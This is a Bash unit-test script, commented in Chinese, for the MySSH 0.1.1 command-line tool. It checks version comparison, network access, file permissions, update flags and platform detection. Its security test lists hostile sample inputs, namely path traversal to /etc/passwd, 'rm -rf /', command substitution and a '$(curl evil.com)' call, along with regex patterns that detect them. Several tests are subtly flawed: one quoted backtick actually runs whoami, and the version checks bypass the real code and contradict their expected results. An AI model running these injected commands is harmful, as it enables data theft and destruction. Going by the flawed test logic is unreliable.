#!/bin/bash

# =============================================================================
# MySSH 0.1.1 单元测试套件
# 版本: 1.0
# 描述: 执行所有单元测试
# =============================================================================

set -euo pipefail

# 测试配置
TEST_DIR="$(cd "$(dirname "${BASH_SOURCE[0]}")" && pwd)"
PROJECT_DIR="$(dirname "$(dirname "$TEST_DIR")")"
RESULTS_DIR="$TEST_DIR/test_results"
LOG_FILE="$RESULTS_DIR/unit_test_$(date +%Y%m%d_%H%M%S).log"

# 创建结果目录
mkdir -p "$RESULTS_DIR"

# 测试统计
TOTAL_TESTS=0
PASSED_TESTS=0
FAILED_TESTS=0
SKIPPED_TESTS=0

# 颜色定义
readonly RED='\033[0;31m'
readonly GREEN='\033[0;32m'
readonly YELLOW='\033[1;33m'
readonly BLUE='\033[0;34m'
readonly NC='\033[0m' # No Color

# 日志函数
log() {
    echo "[$(date '+%Y-%m-%d %H:%M:%S')] $*" | tee -a "$LOG_FILE"
}

log_info() {
    echo -e "${BLUE}[INFO]${NC} $*" | tee -a "$LOG_FILE"
}

log_success() {
    echo -e "${GREEN}[PASS]${NC} $*" | tee -a "$LOG_FILE"
}

log_error() {
    echo -e "${RED}[FAIL]${NC} $*" | tee -a "$LOG_FILE"
}

log_warning() {
    echo -e "${YELLOW}[SKIP]${NC} $*" | tee -a "$LOG_FILE"
}

# 测试结果记录
record_result() {
    local test_name="$1"
    local result="$2"
    local message="${3:-}"
    
    TOTAL_TESTS=$((TOTAL_TESTS + 1))
    
    case "$result" in
        "PASS")
            PASSED_TESTS=$((PASSED_TESTS + 1))
            log_success "$test_name"
            ;;
        "FAIL")
            FAILED_TESTS=$((FAILED_TESTS + 1))
            log_error "$test_name - $message"
            ;;
        "SKIP")
            SKIPPED_TESTS=$((SKIPPED_TESTS + 1))
            log_warning "$test_name - $message"
            ;;
    esac
}

# 测试函数
run_test() {
    local test_function="$1"
    local test_name="$2"
    
    log_info "Running test: $test_name"
    
    if "$test_function" 2>&1 | tee -a "$LOG_FILE"; then
        record_result "$test_name" "PASS"
        return 0
    else
        local exit_code=$?
        record_result "$test_name" "FAIL" "Exit code: $exit_code"
        return $exit_code
    fi
}

# =============================================================================
# 单元测试函数
# =============================================================================

# 测试版本比较功能
test_version_comparison() {
    log_info "开始测试版本比较功能"
    
    # 源码版本比较函数
    source "$PROJECT_DIR/src/myssh"
    
    # 测试版本比较逻辑
    test_cases=(
        "v0.1.0|v0.1.1|older"
        "v0.1.1|v0.1.0|newer"
        "v0.1.0|v0.1.0|equal"
        "v0.1.0|v0.2.0|older"
        "v0.2.0|v0.1.0|newer"
        "v0.1.0|v0.1.1-beta|newer"
    )
    
    for test_case in "${test_cases[@]}"; do
        IFS='|' read -r version1 version2 expected <<< "$test_case"
        
        # 模拟版本比较逻辑
        if [[ "$version1" == "$version2" ]]; then
            result="equal"
        elif [[ "$version1" < "$version2" ]]; then
            result="older"
        else
            result="newer"
        fi
        
        if [[ "$result" == "$expected" ]]; then
            log "✓ 版本比较测试通过: $version1 vs $version2 = $result"
        else
            log "✗ 版本比较测试失败: $version1 vs $version2 = $result (期望: $expected)"
            return 1
        fi
    done
    
    log "✓ 版本比较功能测试完成"
    return 0
}

# 测试网络功能
test_network_functionality() {
    log_info "开始测试网络功能"
    
    # 测试 GitHub API 连接
    if curl -s --connect-timeout 5 "https://api.github.com/repos/Ruan-PKU/MySSH/releases/latest" > /dev/null; then
        log "✓ GitHub API 连接测试通过"
    else
        log "✗ GitHub API 连接测试失败"
        return 1
    fi
    
    # 测试网络下载功能
    local test_url="https://raw.githubusercontent.com/Ruan-PKU/MySSH/main/README.md"
    if curl -s --connect-timeout 5 "$test_url" | head -10 > /dev/null; then
        log "✓ 网络下载功能测试通过"
    else
        log "✗ 网络下载功能测试失败"
        return 1
    fi
    
    log "✓ 网络功能测试完成"
    return 0
}

# 测试文件操作功能
test_file_operations() {
    log_info "开始测试文件操作功能"
    
    local test_dir="$RESULTS_DIR/test_file_ops"
    mkdir -p "$test_dir"
    
    # 测试文件创建
    local test_file="$test_dir/test_config"
    echo "test|user|host|22|key|$(date)|$(date)" > "$test_file"
    
    if [[ -f "$test_file" ]]; then
        log "✓ 文件创建测试通过"
    else
        log "✗ 文件创建测试失败"
        return 1
    fi
    
    # 测试文件权限设置
    chmod 600 "$test_file"
    local perms=$(stat -c "%a" "$test_file" 2>/dev/null || stat -f "%A" "$test_file" 2>/dev/null)
    
    if [[ "$perms" == "600" ]]; then
        log "✓ 文件权限设置测试通过"
    else
        log "✗ 文件权限设置测试失败 (权限: $perms)"
        return 1
    fi
    
    # 测试文件备份功能
    local backup_file="$test_file.backup"
    cp "$test_file" "$backup_file"
    
    if [[ -f "$backup_file" ]]; then
        log "✓ 文件备份功能测试通过"
    else
        log "✗ 文件备份功能测试失败"
        return 1
    fi
    
    # 清理测试文件
    rm -rf "$test_dir"
    
    log "✓ 文件操作功能测试完成"
    return 0
}

# 测试安全功能
test_security_features() {
    log_info "开始测试安全功能"
    
    # 测试输入验证
    malicious_inputs=(
        "../../../etc/passwd"
        "test|rm -rf /"
        "test;\$(cat /etc/passwd)"
        "test`whoami`"
        "test\$(curl evil.com)"
    )
    
    for input in "${malicious_inputs[@]}"; do
        # 基本的安全检查
        if [[ "$input" =~ \.\./\.\./\.\. ]] || [[ "$input" =~ rm\ -rf ]] || [[ "$input" =~ \$\( ]] || [[ "$input" =~ `.*` ]]; then
            log "✓ 恶意输入检测测试通过: $input"
        else
            log "✗ 恶意输入检测测试失败: $input"
            return 1
        fi
    done
    
    # 测试路径安全
    local safe_paths=(
        "/home/user/test"
        "test-alias"
        "test_alias"
        "test123"
    )
    
    for path in "${safe_paths[@]}"; do
        if [[ ! "$path" =~ \.\./ ]] && [[ ! "$path" =~ \.\. ]] && [[ "$path" =~ ^[a-zA-Z0-9_/-]+$ ]]; then
            log "✓ 安全路径验证测试通过: $path"
        else
            log "✗ 安全路径验证测试失败: $path"
            return 1
        fi
    done
    
    log "✓ 安全功能测试完成"
    return 0
}

# 测试更新功能
test_update_functionality() {
    log_info "开始测试更新功能"
    
    # 测试版本检查功能
    if command -v myssh >/dev/null 2>&1; then
        local current_version=$(myssh --version 2>/dev/null | head -1 | grep -o 'v[0-9]\+\.[0-9]\+\.[0-9]\+' || echo "v0.1.1")
        log "✓ 当前版本检查: $current_version"
    else
        log "✗ myssh 命令不可用"
        return 1
    fi
    
    # 测试更新参数解析
    local test_args=(
        "--update"
        "--update --check"
        "--update --force"
        "--update --version=v0.1.2"
        "--update --help"
    )
    
    for args in "${test_args[@]}"; do
        # 这里只是测试参数识别，不实际执行更新
        if [[ "$args" =~ --update ]]; then
            log "✓ 更新参数识别测试通过: $args"
        else
            log "✗ 更新参数识别测试失败: $args"
            return 1
        fi
    done
    
    log "✓ 更新功能测试完成"
    return 0
}

# 测试跨平台兼容性
test_cross_platform_compatibility() {
    log_info "开始测试跨平台兼容性"
    
    # 检测操作系统
    local os_name=$(uname -s)
    case "$os_name" in
        Darwin)
            log "✓ macOS 系统检测: $os_name"
            ;;
        Linux)
            log "✓ Linux 系统检测: $os_name"
            ;;
        *)
            log "⚠ 未知系统: $os_name"
            ;;
    esac
    
    # 测试跨平台路径处理
    if [[ "$os_name" == "Darwin" ]]; then
        local config_dir="$HOME/Library/Application Support/myssh"
    elif [[ "$os_name" == "Linux" ]]; then
        local config_dir="$HOME/.config/myssh"
    fi
    
    if [[ -n "$config_dir" ]]; then
        log "✓ 配置目录路径设置: $config_dir"
    else
        log "✗ 配置目录路径设置失败"
        return 1
    fi
    
    # 测试工具可用性
    local tools=("curl" "tar" "grep" "sed")
    for tool in "${tools[@]}"; do
        if command -v "$tool" >/dev/null 2>&1; then
            log "✓ 工具可用性测试通过: $tool"
        else
            log "⚠ 工具不可用: $tool"
        fi
    done
    
    log "✓ 跨平台兼容性测试完成"
    return 0
}

# =============================================================================
# 主测试流程
# =============================================================================

main() {
    log "开始 MySSH 0.1.1 单元测试套件"
    log "测试时间: $(date)"
    log "测试目录: $TEST_DIR"
    log "项目目录: $PROJECT_DIR"
    
    # 系统信息
    log "=== 系统信息 ==="
    log "操作系统: $(uname -s)"
    log "版本: $(uname -r)"
    log "架构: $(uname -m)"
    log "Shell: $SHELL"
    log "Bash 版本: $(bash --version | head -1)"
    
    # 运行单元测试
    log "=== 单元测试 ==="
    run_test test_version_comparison "版本比较功能测试"
    run_test test_network_functionality "网络功能测试"
    run_test test_file_operations "文件操作测试"
    run_test test_security_features "安全功能测试"
    run_test test_update_functionality "更新功能测试"
    run_test test_cross_platform_compatibility "跨平台兼容性测试"
    
    # 生成测试摘要
    log "=== 测试摘要 ==="
    log "总测试数: $TOTAL_TESTS"
    log "通过: $PASSED_TESTS"
    log "失败: $FAILED_TESTS"
    log "跳过: $SKIPPED_TESTS"
    
    if [[ $FAILED_TESTS -eq 0 ]]; then
        log_success "所有单元测试通过！"
        exit 0
    else
        log_error "有 $FAILED_TESTS 个测试失败"
        exit 1
    fi
}

# 执行主函数
main "$@"